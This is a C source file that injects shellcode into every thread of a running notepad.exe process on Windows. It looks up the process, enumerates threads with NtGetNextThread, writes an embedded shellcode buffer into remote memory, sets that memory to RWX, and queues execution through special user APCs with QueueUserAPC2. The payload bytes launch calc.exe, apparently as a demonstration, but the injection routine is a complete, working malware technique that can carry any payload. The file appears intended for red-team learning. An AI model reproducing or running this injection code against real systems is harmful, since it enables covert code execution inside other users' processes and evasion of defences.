/*
*  apc-queueuserapc2.c, attach APC callbacks to every thread in a process using NtGetNextThread and QueueUserAPC2
*  compilation: cl.exe apc-queueuserapc2.c /W0
*  Note: QueueUserAPC2 was added in Windows 11, version 21H2 (build 22000) and is also available on Windows Server 2022 and newer
*/
#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>
#include <wchar.h>
#include <stdbool.h>

// NtGetNextThread, https://ntdoc.m417z.com/ntgetnextthread
typedef NTSTATUS (NTAPI *pNtGetNextThread)(
    HANDLE ProcessHandle,
    HANDLE ThreadHandle,
    ACCESS_MASK DesiredAccess,
    ULONG HandleAttributes,
    ULONG Flags,
    PHANDLE NewThreadHandle
);

#ifndef STATUS_NO_MORE_ENTRIES
#define STATUS_NO_MORE_ENTRIES ((NTSTATUS)0x8000001AL)
#endif

// Adapted from Pavel Yosifovich's Enumerate Processes (part 1): https://www.youtube.com/watch?v=IZULG6I4z5U
DWORD FindPidByName(const wchar_t* processName) {
    DWORD pid = 0;
    // Force the Wide-character version of the struct
    PROCESSENTRY32W entry; 
    entry.dwSize = sizeof(PROCESSENTRY32W);

    // Create a snapshot of the system processes
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);

    if (snapshot != INVALID_HANDLE_VALUE) {
        // Force the Wide-character version of the API
        if (Process32FirstW(snapshot, &entry)) {
            do {
                // Now both sides are Wide strings, so _wcsicmp works!
                //if (_wcsicmp(processName, entry.szExeFile) == 0) {
                if (lstrcmpiW(processName, entry.szExeFile) == 0) {
                    pid = entry.th32ProcessID;
                    break;
                }
            } while (Process32NextW(snapshot, &entry));
        }
        CloseHandle(snapshot);
    }
    return pid;
}

int main(void) {
	unsigned char buf[] =
		"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50\x52"
		"\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52\x18\x48"
		"\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9"
		"\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41"
		"\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52\x20\x8b\x42\x3c\x48"
		"\x01\xd0\x8b\x80\x88\x00\x00\x00\x48\x85\xc0\x74\x67\x48\x01"
		"\xd0\x50\x8b\x48\x18\x44\x8b\x40\x20\x49\x01\xd0\xe3\x56\x48"
		"\xff\xc9\x41\x8b\x34\x88\x48\x01\xd6\x4d\x31\xc9\x48\x31\xc0"
		"\xac\x41\xc1\xc9\x0d\x41\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c"
		"\x24\x08\x45\x39\xd1\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0"
		"\x66\x41\x8b\x0c\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04"
		"\x88\x48\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59"
		"\x41\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48"
		"\x8b\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
		"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b\x6f"
		"\x87\xff\xd5\xbb\xe0\x1d\x2a\x0a\x41\xba\xa6\x95\xbd\x9d\xff"
		"\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0\x75\x05\xbb"
		"\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff\xd5\x63\x61\x6c"
		"\x63\x2e\x65\x78\x65\x00";

    const wchar_t* processName = L"notepad.exe";
    DWORD pid = FindPidByName(processName);

    if (pid == 0) {
        fprintf(stderr, "[ERROR] Failed to obtain process ID!\n");
        return 1;
    }

    printf("PID found: %lu\n", pid);

    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtdll) {
        return 1;
    }

    pNtGetNextThread NtGetNextThread =
        (pNtGetNextThread)GetProcAddress(hNtdll, "NtGetNextThread");

    if (!NtGetNextThread) {
        printf("NtGetNextThread not found.\n");
        return 1;
    }

    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!hProcess) {
        printf("OpenProcess failed (error %lu)\n", GetLastError());
        return 1;
    }

    HANDLE hThread = NULL;
    HANDLE hNextThread = NULL;
    NTSTATUS status;

    printf("Threads for PID %lu:\n", pid);	

	// PI variables
	PVOID remoteBuffer;
	DWORD lpOldProtect;

    while (TRUE) {				
        status = NtGetNextThread(
            hProcess,
            hThread,
            THREAD_QUERY_LIMITED_INFORMATION | THREAD_SET_CONTEXT,
            0,
            0,
            &hNextThread
        );

        if (hThread) {
            CloseHandle(hThread);
        }

        if (status == STATUS_NO_MORE_ENTRIES || status != 0) {
            break;
        }

        hThread = hNextThread;
        printf("  Thread ID: %lu\n", GetThreadId(hThread));

		printf("Running QueueUserAPC\n");

		// Allocate
		// If VirtualAllocEx succeeds, the return value is the base address of the allocated region of pages.
		remoteBuffer = VirtualAllocEx(hProcess, NULL, sizeof buf, (MEM_RESERVE | MEM_COMMIT), PAGE_READWRITE);
		if(remoteBuffer == NULL) {
			printf("VirtualAllocEx failed: %u.\n", GetLastError());
			return -1;
		}
		printf("[*] Memory allocated at: 0x%016llx\n", remoteBuffer);
		
		// Write
		WriteProcessMemory(hProcess, remoteBuffer, buf, sizeof buf, NULL);
		printf("[*] Wrote shellcode to the process in allocated buffer.\n");

		// Update protection
		BOOL updateMemoryProtection = VirtualProtectEx(hProcess, remoteBuffer, sizeof buf, PAGE_EXECUTE_READWRITE, &lpOldProtect);
		if(updateMemoryProtection == false) {
			printf("[ERROR] Failed to update memory protection (updating from RW to RWX)! Using addresss: 0x%016llx, Error: %lu\n", remoteBuffer, GetLastError());
			VirtualFree(remoteBuffer, 0, MEM_RELEASE);
			return -1;
		}		
		printf("[*] Updated memory segment to RWX.\n");

		// Queue APC callback
		printf("[*] Queueing the call to the remoteBuffer\n");
		DWORD queueAPCStatus = QueueUserAPC2((PAPCFUNC)remoteBuffer, hThread, (ULONG_PTR)remoteBuffer, QUEUE_USER_APC_FLAGS_SPECIAL_USER_APC);
		if (queueAPCStatus == 0) {
			printf("ERROR: Failed to queue the call to the remoteBuffer: %u.\n", GetLastError());
			return -1;
		}
    }

	DWORD waitStatus = WaitForSingleObject(hProcess, INFINITE);
	if (waitStatus == WAIT_FAILED) {
		printf("ERROR: WaitForSingleObject failed: %u.\n", GetLastError());
		// Handle this error appropriately.
		VirtualFreeEx(hProcess, remoteBuffer, 0, MEM_RELEASE);
		CloseHandle(hThread);
		CloseHandle(hProcess);
		return -1;
	}

	// Clean up resources
	VirtualFreeEx(hProcess, remoteBuffer, 0, MEM_RELEASE);
	CloseHandle(hThread);
	CloseHandle(hProcess);

    return 0;
}